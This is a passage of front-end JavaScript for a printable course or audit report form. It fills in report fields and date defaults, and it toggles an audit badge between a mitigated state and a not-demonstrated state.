  let dateVal = document.getElementById('rep-date').value;

  if (!dateVal) {
    const today = new Date();
    dateVal = today.toISOString().split('T')[0];
    document.getElementById('rep-date').value = dateVal;
  }

  // Map to printable tags
  document.getElementById('print-view-course').textContent = course.toUpperCase();
  document.getElementById('print-view-instructor').textContent = instructor;
  document.getElementById('print-view-institution').textContent = instName.toUpperCase();
  document.getElementById('print-view-date').textContent = dateVal;
}

// Hides or formats audit box in printed document if validation checkbox is ticked off
function toggleReportAuditBlock(boxId, isToggledOn) {
  const block = document.getElementById(boxId);
  if (!block) return;

  if (isToggledOn) {
    block.style.display = 'block';
    block.style.opacity = '1';
    
    // Alter verification badge
    const badge = block.querySelector('.audit-badge');
    badge.className = 'audit-badge verified';
    badge.innerHTML = `<i class="fa-solid fa-circle-check"></i> Demonstrated &amp; Mitigated`;
  } else {
    block.style.opacity = '0.4';
    
    const badge = block.querySelector('.audit-badge');
    badge.className = 'audit-badge unverified';
    badge.innerHTML = `<i class="fa-solid fa-triangle-exclamation"></i> Testing Postponed / Not Demonstrated`;
  }
}
